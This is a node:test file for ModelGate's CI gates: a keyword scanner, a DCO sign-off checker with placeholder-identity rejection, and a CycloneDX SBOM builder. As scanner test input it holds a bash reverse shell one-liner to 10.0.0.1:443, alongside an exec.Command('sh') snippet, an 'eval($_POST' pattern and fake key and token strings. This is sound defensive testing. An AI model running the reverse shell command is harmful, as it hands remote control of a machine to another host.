// test-gates.mjs — offline tests for the ModelGate CI gates (node:test).
// Run: node --test ci/test-gates.mjs
import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { fileURLToPath } from "node:url";

import { scanFile, scanTree } from "./check-keywords.mjs";
import { checkCommit } from "./check-dco.mjs";
import { buildBom, validateBom } from "./sbom.mjs";

const ciDir = dirname(fileURLToPath(import.meta.url));
const repoRoot = join(ciDir, "..");

test("clean production Go file yields no findings", () => {
  const out = scanFile("internal/scan/analyze.go", "package scan\nfunc run() {}\n");
  assert.deepEqual(out, []);
});

test("exec in production Go is blocked", () => {
  const out = scanFile("internal/scan/evil.go", 'package scan\nvar c = exec.Command("sh")\n');
  assert.equal(out.length, 1);
  assert.equal(out[0].rule, "SCOPE-EXEC-001");
});

test("exec in tests and rule files is allowed", () => {
  assert.deepEqual(scanFile("internal/scan/evil_test.go", "exec.Command(\"sh\")"), []);
  assert.deepEqual(scanFile("internal/scan/rules.go", '"os/exec"'), []);
});

test("unsafe-based dynamic loading is blocked in production", () => {
  const out = scanFile("internal/x.go", "package x\nimport \"unsafe\"\n");
  assert.equal(out[0]?.rule, "SCOPE-EVAL-001");
});

test("reverse shell one-liner is blocked in any file type", () => {
  const marker = "bash -i >& /dev/tcp/10.0.0.1/443 2>&1";
  const out = scanFile("notes.md", marker);
  assert.equal(out[0]?.rule, "OFFENSE-REVSHELL-001");
});

test("private key material is blocked", () => {
  const key = "-----BEGIN RSA PRIVATE KEY-----\nMIIE\n-----END RSA PRIVATE KEY-----";
  assert.equal(scanFile("docs/key.md", key)[0]?.rule, "SCOPE-SECRETS-001");
});

test("fake tokens are blocked", () => {
  assert.equal(scanFile("a.md", "token hf_AbCdEfGhIjKlMnOpQrStUvWxYz0123456789")[0]?.rule, "SCOPE-SECRETS-001");
});

test("detection-rule context is not treated as offense", () => {
  // The scanner's own rules legitimately mention dangerous APIs.
  const out = scanFile("internal/scan/rules.go", 'pattern: "eval($_POST", why: "x"');
  assert.deepEqual(out, []);
});

test("the repository passes its own keyword gate", () => {
  const findings = scanTree(repoRoot);
  assert.deepEqual(findings, [], JSON.stringify(findings, null, 2));
});

test("keyword gate CLI exits 0 on the repository", () => {
  const out = execFileSync(
    process.execPath,
    [join(ciDir, "check-keywords.mjs"), "--root", repoRoot],
    { encoding: "utf8" },
  );
  assert.match(out, /clean/);
});

test("keyword gate CLI exits 1 on a finding", () => {
  const dir = mkdtempSync(join(tmpdir(), "mg-gate-"));
  try {
    writeFileSync(join(dir, "bad.md"), "bash -i >& /dev/tcp/10.0.0.1/443 2>&1\n");
    let code = 0;
    let out = "";
    try {
      out = execFileSync(process.execPath, [join(ciDir, "check-keywords.mjs"), "--root", dir], {
        encoding: "utf8",
      });
    } catch (err) {
      code = err.status;
      out = `${err.stdout ?? ""}${err.stderr ?? ""}`;
    }
    assert.equal(code, 1, out);
    assert.match(out, /OFFENSE-REVSHELL-001/);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("dco accepts a matching sign-off", () => {
  const res = checkCommit("feat: x", "Signed-off-by: Trung <trung@example.com>", "trung@example.com");
  assert.equal(res.ok, true);
});

test("dco rejects a missing sign-off", () => {
  const res = checkCommit("feat: x", "", "trung@example.com");
  assert.equal(res.ok, false);
  assert.match(res.reason, /missing/);
});

test("dco rejects a mismatched sign-off", () => {
  const res = checkCommit("feat: x", "Signed-off-by: Other <other@example.com>", "trung@example.com");
  assert.equal(res.ok, false);
  assert.match(res.reason, /does not match/);
});

test("dco exempts GitHub App bot commits (Dependabot cannot sign off)", () => {
  const res = checkCommit("build(deps): bump actions/checkout from 4 to 7", "", "49699333+dependabot[bot]@users.noreply.github.com");
  assert.equal(res.ok, true);
});

test("dco still requires sign-off from a human noreply address", () => {
  const res = checkCommit("feat: x", "", "12345+someone@users.noreply.github.com");
  assert.equal(res.ok, false);
  assert.match(res.reason, /missing Signed-off-by/);
});

// A matching but obviously fake identity is not a DCO sign-off. The gate
// cannot prove who signed; it only rejects identities nobody can hold.
for (const [label, name, email] of [
  ["template placeholder (German)", "DEIN NAME", "deine@mail"],
  ["template placeholder (English)", "Your Name", "your.email@example.com"],
  ["single-label domain", "OpenCode", "opencode@localhost"],
  ["reserved .invalid", "Dev", "dev@host.invalid"],
  ["reserved .test", "Dev", "dev@ci.test"],
  ["reserved .localhost", "Dev", "dev@box.localhost"],
  ["reserved .example", "Dev", "dev@corp.example"],
]) {
  test(`dco rejects a placeholder identity: ${label}`, () => {
    const res = checkCommit("feat: x", `Signed-off-by: ${name} <${email}>`, email);
    assert.equal(res.ok, false, label);
    assert.match(res.reason, /placeholder/);
  });
}

test("dco rejects a placeholder name with a real-looking email", () => {
  const res = checkCommit("feat: x", "Signed-off-by: Your Name <dev@example.org>", "dev@example.org");
  assert.equal(res.ok, false);
  assert.match(res.reason, /placeholder/);
});

test("dco keeps accepting ordinary identities (no allow-list)", () => {
  for (const email of ["trung@example.com", "12345+someone@users.noreply.github.com", "a.b@sub.domain.de"]) {
    const res = checkCommit("feat: x", `Signed-off-by: Some One <${email}>`, email);
    assert.equal(res.ok, true, email);
  }
});

test("sbom builds a valid CycloneDX 1.6 document", () => {
  const bom = buildBom(
    [
      { Path: "github.com/trungminhdo4-glitch/modelgate", Version: "", Main: true },
      { Path: "golang.org/x/text", Version: "v0.14.0" },
    ],
    { serial: "11111111-2222-3333-4444-555555555555", timestamp: "2026-11-11T12:00:00Z", toolVersion: "1.0.0" },
  );
  assert.deepEqual(validateBom(bom), []);
  assert.equal(bom.bomFormat, "CycloneDX");
  assert.equal(bom.specVersion, "1.6");
  assert.equal(bom.components[0].type, "application");
  assert.equal(bom.components[1].type, "library");
  assert.equal(bom.components[1].purl, "pkg:golang/golang.org/x/text@v0.14.0");
});

test("sbom validation rejects bad documents", () => {
  assert.ok(validateBom({ bomFormat: "SPDX", specVersion: "1.6", components: [] }).length >= 2);
  assert.ok(validateBom({ bomFormat: "CycloneDX", specVersion: "1.6", components: [{ type: "nope" }] }).length >= 1);
});

test("sbom CLI writes a parseable document", () => {
  const dir = mkdtempSync(join(tmpdir(), "mg-sbom-"));
  const outPath = join(dir, "sbom.cdx.json");
  try {
    execFileSync(
      process.execPath,
      [join(ciDir, "sbom.mjs"), "--out", outPath, "--timestamp", "2026-11-11T12:00:00Z", "--tool-version", "1.0.0"],
      { cwd: repoRoot, encoding: "utf8" },
    );
    const bom = JSON.parse(readFileSync(outPath, "utf8"));
    assert.deepEqual(validateBom(bom), []);
    assert.ok(bom.components.some((c) => c.name === "github.com/trungminhdo4-glitch/modelgate"));
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

// --- check-dco on a pull_request checkout ----------------------------------
// actions/checkout puts HEAD on GitHub's synthetic merge commit, which carries
// no Signed-off-by line. The gate must judge only the commits the PR adds.

function dcoRepo() {
  const dir = mkdtempSync(join(tmpdir(), "modelgate-dco-"));
  const env = { ...process.env, GIT_CONFIG_GLOBAL: join(dir, "none"), GIT_CONFIG_NOSYSTEM: "1" };
  const g = (...args) => execFileSync("git", ["-c", "user.name=Dev", "-c", "user.email=dev@example.com", ...args], { cwd: dir, env, encoding: "utf8" });
  g("init", "-q", "-b", "main");
  const signed = "Signed-off-by: Dev <dev@example.com>";
  writeFileSync(join(dir, "a.txt"), "a\n");
  g("add", "a.txt");
  g("commit", "-q", "-m", "base", "-m", signed);
  g("checkout", "-q", "-b", "feature");
  writeFileSync(join(dir, "b.txt"), "b\n");
  g("add", "b.txt");
  g("commit", "-q", "-m", "feature", "-m", signed);
  g("checkout", "-q", "main");
  writeFileSync(join(dir, "c.txt"), "c\n");
  g("add", "c.txt");
  g("commit", "-q", "-m", "main moves on", "-m", signed);
  g("branch", "-q", "base-ref");
  g("merge", "-q", "--no-ff", "-m", "Merge feature into main", "feature");
  return { dir, env, g };
}

function runDco(dir, env, base) {
  try {
    const out = execFileSync(process.execPath, [join(ciDir, "check-dco.mjs"), base], { cwd: dir, env, encoding: "utf8" });
    return { status: 0, out };
  } catch (err) {
    return { status: err.status, out: String(err.stdout ?? "") };
  }
}

test("check-dco ignores the unsigned merge commit of a pull_request checkout", () => {
  const { dir, env } = dcoRepo();
  try {
    const res = runDco(dir, env, "base-ref");
    assert.equal(res.status, 0, res.out);
    assert.match(res.out, /1 commit\(s\) signed off/);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

test("check-dco still rejects an unsigned commit next to a merge commit", () => {
  const { dir, env, g } = dcoRepo();
  try {
    writeFileSync(join(dir, "d.txt"), "d\n");
    g("add", "d.txt");
    g("commit", "-q", "-m", "unsigned");
    const res = runDco(dir, env, "base-ref");
    assert.equal(res.status, 1, res.out);
    assert.match(res.out, /missing Signed-off-by line/);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});
